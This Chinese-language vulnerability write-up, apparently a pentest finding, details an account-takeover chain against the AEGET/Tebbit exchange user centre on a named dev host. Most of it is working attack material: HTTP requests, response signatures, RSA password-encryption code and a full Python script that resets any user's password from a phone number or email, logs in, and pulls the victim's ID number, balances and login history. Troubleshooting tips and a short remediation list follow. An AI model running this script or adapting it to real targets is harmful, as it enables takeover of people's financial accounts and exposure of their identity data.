# AEGET / Tebbit 用户中心：密码找回链免短信验证码 → 任意账号密码重置与接管

> 关联条目：`aeget-uc-p-register-verifycode-geetest-bypass`（同套代码的注册绕过 + login/second 免验证码）。
> 本条补的是 **reset 链**：不新建账号，直接把**已存在账号**的密码改掉并接管。两者前置与密码加密口径完全一致。

## 0. 前置条件（缺一不可）

1. 目标为不挂 `fl_js_validator_269` 反爬的 dev 部署（裸 curl 能直接拿 JSON）。实测为 `https://aeget.linkdevnetwork.com`，`tenantId=3`。
2. 所有 `/uc/p/*` 请求必须带三个公共头，缺了会走错路由：
   ```
   platform: web
   version: 1.0.0
   tenantId: 3
   ```
3. 从前端 `main.<hash>.chunk.js` 取 RSA 公钥（grep `MIGfMA0GCSqGSIb3` / `encrypt`）。
4. 密码用 **PKCS#1 v1.5** 加密：明文 >117 字节时按 117 字节分段，密文段用英文逗号拼接，再整体 base64。
5. 只需要知道受害者用户名（手机号或邮箱）——不需要其密码、不需要短信验证码、不需要登录态。

## 1. 密码加密

```python
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
import base64

def load_pub(s):
    if "BEGIN PUBLIC KEY" not in s:
        s = "-----BEGIN PUBLIC KEY-----\n" + s + "\n-----END PUBLIC KEY-----"
    return serialization.load_pem_public_key(s.encode())

def rsa_enc(plain: str, pubkey) -> str:
    raw = plain.encode()
    parts = [raw[i:i+117] for i in range(0, len(raw), 117)] or [b""]
    return base64.b64encode(
        b",".join(pubkey.encrypt(p, padding.PKCS1v15()) for p in parts)
    ).decode()
```

## 2. 四步拿下一个已存在账号

### 2.1 reset/first —— 无条件发票据（不需要密码/短信/登录态）

```http
POST /uc/p/reset/first HTTP/1.1
Host: aeget.linkdevnetwork.com
platform: web
version: 1.0.0
tenantId: 3
Content-Type: application/x-www-form-urlencoded

username=<受害者手机号或邮箱>&telCountryCode=86
```

回显：
```json
{"code":-10022,"msg":"<uuid>#<username>_3","data":"86#<username>"}
```

**判据：`code` 是 -10022 但 `msg` 就是 `prefixAuth`**（形如 `uuid#手机号_租户号`），不是错误信息。`data` 回显 `国家码#手机号`，可用于确认账号存在。

### 2.2 reset/second —— 仅凭票据改密，全程无验证码字段

```http
POST /uc/p/reset/second HTTP/1.1
Host: aeget.linkdevnetwork.com
platform: web
version: 1.0.0
tenantId: 3
Content-Type: application/x-www-form-urlencoded

prefixAuth=<上一步 msg>&newPassword=<RSA_PKCS1v15(新密码)>
```

回显：
```json
{"code":0,"msg":"success","data":null}
```

请求体里**根本没有** `phoneCode` / `verifyCode` 字段，服务端也不要求它们。这就是核心缺陷。

### 2.3 login/first —— 用新密码换登录票据

```http
POST /uc/p/login/first HTTP/1.1
Host: aeget.linkdevnetwork.com
platform: web
version: 1.0.0
tenantId: 3
Content-Type: application/x-www-form-urlencoded

username=<受害者手机号>&telCountryCode=86&password=<RSA_PKCS1v15(新密码)>
```

回显：
```json
{"code":-10022,"msg":"<新uuid>#<username>_3","data":"86#<username>"}
```

拿到新密码对应的 `prefixAuth`，即证明 2.2 的改密确实生效。

### 2.4 login/second —— 不带 phoneCode 直接签发 JWT

```http
POST /uc/p/login/second HTTP/1.1
Host: aeget.linkdevnetwork.com
platform: web
version: 1.0.0
tenantId: 3
Content-Type: application/x-www-form-urlencoded

prefixAuth=<上一步 msg>
```

回显：
```json
{"code":0,"msg":"success","data":{"ticket":"","token":"eyJhbGciOiJSUzI1NiJ9...."}}
```

对照：`POST /uc/p/login/second {}` → `{"code":-1,"msg":"invalid_prefixAuth"}`。
即第二因子（短信）在这一步同样形同虚设。

### 2.5 接管证明（只读验证）

```http
GET /uc/u/user/infos HTTP/1.1
Host: aeget.linkdevnetwork.com
platform: web
version: 1.0.0
Authorization: Bearer <token>
```

回显含 `id / tel / email / nickname / realName / idNo / kycLevel / createTime / isChannel`。
进一步可读：

```
GET /pro/u/balance/list          # 各币种余额
GET /uc/u/user/login/log         # 登录历史（total + 历史 IP）
GET /pro/u/invitation/reward/amount
GET /otc/order/list
GET /otc/user/info
```

判据：`createTime` 早于本次任务时间 → 证实是既有真实用户，不是自建账号。

## 3. 完整脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""AEGET /uc/p/reset 链：任意账号密码重置 -> 登录接管"""
import argparse, base64, json, sys
import requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

def load_pub(s):
    s = s.strip()
    if "BEGIN PUBLIC KEY" not in s:
        s = "-----BEGIN PUBLIC KEY-----\n" + s + "\n-----END PUBLIC KEY-----"
    return serialization.load_pem_public_key(s.encode())

def rsa_enc(plain, pub):
    raw = plain.encode()
    parts = [raw[i:i+117] for i in range(0, len(raw), 117)] or [b""]
    return base64.b64encode(b",".join(pub.encrypt(p, padding.PKCS1v15()) for p in parts)).decode()

def hdr(t):
    return {"platform": "web", "version": "1.0.0", "tenantId": str(t),
            "Content-Type": "application/x-www-form-urlencoded"}

def post(s, url, t, data):
    r = s.post(url, data=data, headers=hdr(t), timeout=20, verify=False)
    try: return r.status_code, r.json()
    except Exception: return r.status_code, r.text[:500]

def get(s, url, tok):
    h = {"platform": "web", "version": "1.0.0", "Authorization": "Bearer " + tok}
    r = s.get(url, headers=h, timeout=20, verify=False)
    try: return r.status_code, r.json()
    except Exception: return r.status_code, r.text[:500]

requests.packages.urllib3.disable_warnings()
ap = argparse.ArgumentParser()
ap.add_argument("--base", required=True)
ap.add_argument("--tenant", default="3")
ap.add_argument("--username")
ap.add_argument("--country", default="86")
ap.add_argument("--newpass", default="Pwned!2026_ok")
ap.add_argument("--pubkey-file")
a = ap.parse_args()
base = a.base.rstrip("/")
s = requests.Session()
pub = load_pub(open(a.pubkey_file).read())

st, js = post(s, base + "/uc/p/reset/first", a.tenant,
              {"username": a.username, "telCountryCode": a.country})
print("[1] reset/first", st, js)
prefix = js["msg"]

st, js = post(s, base + "/uc/p/reset/second", a.tenant,
              {"prefixAuth": prefix, "newPassword": rsa_enc(a.newpass, pub)})
print("[2] reset/second", st, js)

st, js = post(s, base + "/uc/p/login/first", a.tenant,
              {"username": a.username, "telCountryCode": a.country,
               "password": rsa_enc(a.newpass, pub)})
print("[3] login/first", st, js)

st, js = post(s, base + "/uc/p/login/second", a.tenant, {"prefixAuth": js["msg"]})
print("[4] login/second", st, js)
tok = js["data"]["token"]

print("[5]", get(s, base + "/uc/u/user/infos", tok))
print("[6]", get(s, base + "/pro/u/balance/list", tok))
print("[7]", get(s, base + "/uc/u/user/login/log", tok))
```

## 4. 判据速查

| 现象 | 结论 |
|---|---|
| reset/first → `code:-10022`，msg 为 `uuid#name_3` | 拿到 prefixAuth，账号存在 |
| reset/second 只带 prefixAuth+newPassword → `code:0 success` | 改密成功，验证码未校验 |
| login/first 用新密码 → `code:-10022` + 新 uuid | 新密码确实生效 |
| login/second 只带 prefixAuth → `code:0` + RS256 JWT | 登录第二因子失效 |
| `/uc/u/user/infos` 返回目标资料，createTime 早于任务时间 | 接管真实用户成立 |
| reset/first 返回 `code:-1` / 账号不存在 | 用户名错或 tenantId 不匹配 |

## 5. 失败常见原因

1. 缺 `platform/version/tenantId` 头 → 网关路由错误，返回 404 或通用错误。
2. tenantId 与白标部署不符 → 换 3 或其他租户号逐个试。
3. 密码未按 PKCS1v15 分段加密 / 未逗号拼接 / 未 base64 → 返回密码错误，看起来像改密失败。
4. 目标挂 `fl_js_validator_269` → 403 / 挑战页 / 空 body，先解决反爬。
5. **主站生产 `aeget.com`** 的 `/uc/p/*` 强制校验 GeeTest `judgeToken`，任意伪造值返回 `Verification timeout`；且 dev 签发的 JWT 在 prod 被 403。生产端需先绕过 GeeTest 才能复现，本条未打通生产。
6. `reset/first` 的 `msg` 不是票据而是其他文案 → 该部署已修（加了用户存在性/风控限制），别再往 reset/second 打。

## 6. 影响面

任意已注册用户（含 KYC 用户、渠道/代理商账号）可被仅凭用户名（手机号/邮箱）接管：

- 读取实名信息、身份证号、邮箱、KYC 等级；
- 读取各币种资产余额、OTC 订单、邀请奖励；
- 读取完整登录历史与历史 IP；
- 若账号已开通提币或 API Key，接管者可直接操作资金与 API。

属于账号体系完全失守（CRITICAL）。

## 7. 修复要点

1. `reset/first` 校验用户存在性与风控，`reset/second` 强制服务端校验与手机号/邮箱绑定的、一次性、限时的验证码。
2. `login/second` 强制校验 phoneCode，并与 `prefixAuth` 绑定（一次性、限时、绑定用户名与设备）。
3. GeeTest judgeToken 必须在服务端向极验二次校验，不能只判“非空/未知即通过”。
4. 网关层统一拦截未完成第二因子的会话，禁止 `prefixAuth` 直接换 JWT。
